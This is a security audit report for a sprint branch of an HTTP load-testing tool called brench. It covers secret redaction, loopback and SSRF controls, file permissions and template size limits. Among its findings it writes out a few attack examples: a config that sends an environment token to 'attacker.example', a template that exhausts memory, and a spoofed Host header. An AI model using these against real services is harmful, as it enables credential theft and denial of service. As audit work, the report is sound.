# Sprint 17 round 2: security audit (s17/r2-security)

Branch `s17/r2-security`, cut from `sprint17` c6feee3 and merged with `sprint17` e537c60 (s17/web: `--allow-loopback`, trash, local-target scopes) on request; no conflicts. Localhost only: ports 20860-20861, binaries and scratch `APPDATA` in `C:\Users\Admin\dev\brench-research\s17-r2-security-bin\`.

## Findings

| # | Severity | Finding | Proof | Fix |
|---|---|---|---|---|
| 1 | High | **Run log kept curl secrets written attached to a short option.** `brench curl -- curl URL -HAuthorization:\ Bearer x -uuser:pw` (and `-sSu user:pw`, `-bsid=1`, `-dpw=1`) went into `runs.commands.json` as typed; brench's curl parser accepts these forms, `redactArgs` only knew `-H value` / `-H=value`. | `TestRedactArgs` cases fail before the fix; real run after the fix: `"-HAuthorization: [redacted]", "-u[redacted]"` | 46ca7cc |
| 2 | Medium | **CLI reports and run history kept `X-Hub-Signature*`, `X-Signature`, `X-CSRF`, `X-XSRF` header values** that brench serve's history hides (the CLI had its own shorter list). | `brench run ... -H "X-Hub-Signature-256: sha256=deadbeefSECRET" -H "X-CSRF: csrfSECRET"` -> both values in `runs.json`; `TestRedactResultHeadersMatchServe` | 6689c6c (one rule: `loadtest.SensitiveHeader`) |
| 3 | Medium | **`brench mcp` let every tool call reach loopback when `ALLOW_LOOPBACK=true` was in its environment**, without the call's `"allowPrivate": true` (the two-key rule only covered `AllowPrivate`; `callLimits` copied `AllowLoopback` through). A prompt-injected agent could load this machine's services. | `TestLoopbackNeedsTheCallsKey`: a loopback run went through with no opt-in before the fix | c3e0bc3 (+ b05841f docs) |
| 4 | Medium | **`--exec` server logs were world-readable in a shared dir** on Linux: `/tmp/brench-exec` made 0755 and logs 0644, so another local user could read a dev server's output (DSNs, tokens it prints), or create the dir first and plant a symlink that the next run truncates (`os.Create` follows it); a second user also got "permission denied". | Linux test binary under WSL, old code: `log mode -rw-r--r--, want 0600` | ce0c42f: logs 0600; the default dir must be this user's, 0700 (an older 0755 one is tightened), not a symlink; otherwise a fresh `brench-exec-*` dir. Windows unchanged (`%TEMP%` is per user). |
| 5 | Medium | **Imports wrote a URL's `user:password@` and signature headers as recorded** (.http, Postman, Bruno, HAR; `brench curl --print-config` was fine). | `brench import http/postman/bruno/har` with `https://u:SECRET@host` -> secret in the YAML; `X-Hub-Signature`/`X-Signature` kept | bb8fa95: `https://ann:${env:URL_PASSWORD}@...`, a lone user part -> `${env:URL_USERINFO}`; `signature` added to the import's header rule; docs 1f26424. Real run of the imported file with `URL_PASSWORD` set: 100% ok. |
| 6 | Medium | **Template output had no size limit.** `MAX_BODY_BYTES` checked the template text only: `{{range 600}}{{randString 4096}}{{end}}` (40 bytes) sent a 2.4 MB body per request; `{{range 1000000000}}...` from `POST /api/tests`, `/api/find` or `run_benchmark` grows until the process runs out of memory. | `TestTemplateRenderIsBounded` (before: "a 2457600-byte body was sent, over the 1048576-byte limit") | 0eef7dc: the render stops past `MaxBodyBytes`; the request is not sent and counts as `template output over MAX_BODY_BYTES` (URL, header and body templates; a check template over the limit fails its check). Docs in config.md. |
| 7 | Medium | **brench serve logged the URL as sent**: `msg="test created" url="http://ann:pw-s3cret@...?token=<filled ${env:TOKEN} value>"`, in terminals, log files and container log stores. | `TestCreateLogHidesURLSecrets`; real serve after the fix logs `url="http://redacted@127.0.0.1:20860/?token=redacted"` | 1983ac2 |
| 8 | Medium | **A config refused after `--expand-env` filled it quoted the values** back to the caller: `{"error":"URL \"http:///tok-REAL-s3cret\" has no host"}` from `POST /api/tests`, `/api/find`, `run_benchmark`, `find_rate`. The docs promise an agent can use a token "without seeing it". | `TestExpandedValuesNotEchoedInErrors` (server), `TestRefusalHidesFilledValues` (mcp) | c293717: `envexpand.Recorder` remembers filled values; refusals show `${env:NAME}` instead. Real serve: `URL "http:///${env:TOKEN}" has no host`. |
| 9 | Low | **`GET /api/trash` named a run by its raw stored URL.** History written by brench is already redacted, so this only shows credentials of runs saved by an older brench or another tool; `GET /api/tests` re-redacts, the trash did not. | `TestTrashRedactsAndRefusesCrossOrigin` | eae3bef |

## Checked, no problem found

- **Origin/Host guard** (`originGuard`) wraps the whole mux: every POST/DELETE (also `text/plain` simple requests) and WebSocket upgrade from another origin gets 403; on a loopback listener a non-loopback `Host` gets 403 (DNS rebinding). Real serve: cross-origin `POST /api/trash/restore` and `POST /api/local-targets` -> 403, `Host: evil.example` -> 403. No GET handler changes state. Body caps: find 1 MiB, local-targets 1 KiB, trash restore 4 KiB.
- **`/api/local-targets`** flips only on a loopback listener with no `--allowed-hosts`/`--cors` and a loopback peer without forwarding headers.
- **Loopback scope** (`addrPolicy`): 0.0.0.0, `::`, `::ffff:10.x`, link-local, 100.64/10 stay blocked under `--allow-loopback`; names are checked at dial time (dialer `Control`), so a `*.localhost` or public name resolving to 10.x is refused; the proxy guard refuses `localhost` names; redirects re-checked.
- **SSRF on new request paths**: MCP session renewal and `find --agents`/`/api/find`/`find_rate` go through the engine's guarded client and `ValidateConfig`; import `$ref`/spec fetches and `import mcp` use `NewGuardedClient` + `ValidateTargetURL` (4 MiB cap); `version --check` only on request.
- **gzip/deflate for checks** is read through `io.LimitReader(MaxResponseBodyBytes)`; SSE parsing works on that capped body. Regex checks are RE2 (linear). `randString` capped at 4096.
- **Files from the API/MCP/agents**: `CheckRemoteConfig` refuses data files, protosets, proto files, tls files and `proxy: env`. History, find-runs, llm-runs, profiles, sidecar are written 0600 (temp file + rename).
- **Redaction** of `/api/find` config and steps, MCP results (`safeTarget`, `Redact`), compare/trend/csv endpoints, share uploads, agents' results.
- **XSS**: Server-Timing names and trace ids (target-controlled) are escaped by `html`` ` in web/js/tracing.js and by html/template in reports.
- **govulncheck** (`go run golang.org/x/vuln/cmd/govulncheck@latest ./...`): No vulnerabilities found.

## Not fixed (for the owner / integrator)

1. **`--expand-env` cannot stop a caller from sending an allowed value to a host it chooses**: `{"url": "https://attacker.example/?x=${env:TOKEN}"}` (or a header to that host) delivers the token. Hiding values in results and errors (above) does not change this. A real fix needs a decision: for example expand only in headers, or only for targets listed by the operator (`--env-hosts`). Docs (mcp.md "use a token without seeing it", import.md) should say so until then.
2. **Run-log request items**: `brench POST URL name=ada email=ann@example.com` keeps non-secret-named field values in `runs.commands.json` (by design, so `brench again` works), while an inline `-b` body is redacted. Consistent with the documented rule; flagging as personal data kept locally.
3. **`compare-runs` history** (`internal/compare/store.go`) and MCP report files (`mcp/run.go`) are written 0644, other history 0600. Contents are redacted; tighten for consistency if wanted.
4. **OpenAPI import keeps `servers[].url` userinfo** (deliberate: "example values in a spec are not secrets"; no redaction pass for openapi).
5. **Parse errors quote the raw URL** in the CLI (`invalid URL "https://u:pw@..."`); the user's own terminal, but CI logs keep it. `RedactURL` in `checkTarget` messages would fix it (engine-owned file).
6. NAT64 (`64:ff9b::/96`) and IPv4-compatible IPv6 forms of private addresses are not classed as private; only reachable on NAT64 networks, not provable here.

## Integrator notes

- No web/ JS changes needed. No CLI help, man page or schema changes. Docs: `docs/guide/import.md`, `config.md`, `mcp.md`; site regenerated.
- Behaviour changes: request failing with `template output over MAX_BODY_BYTES` instead of sending an oversized body; MCP loopback now needs the call's `allowPrivate`; imported URLs with a password get `${env:URL_PASSWORD}`; more header names redacted in CLI reports and the run log (`*signature*`, `*csrf*`, `*xsrf*`); `--exec` default log may move to `brench-exec-*` on a shared Linux `/tmp`.
- `exec_private_unix_test.go` runs on Linux/macOS only; I ran it as a cross-compiled test binary under WSL Ubuntu (old code fails `TestExecLogFileMode`, new passes all four exec tests).

## Checks

`gofmt -l .` empty, `go vet ./...` ok, `golangci-lint run` 0 issues (also `GOOS=linux` for internal/cli), `go test ./... -count=1`: 37 packages ok, no failures, `sitegen -check`, `mangen -check`, `schemagen -check` ok.
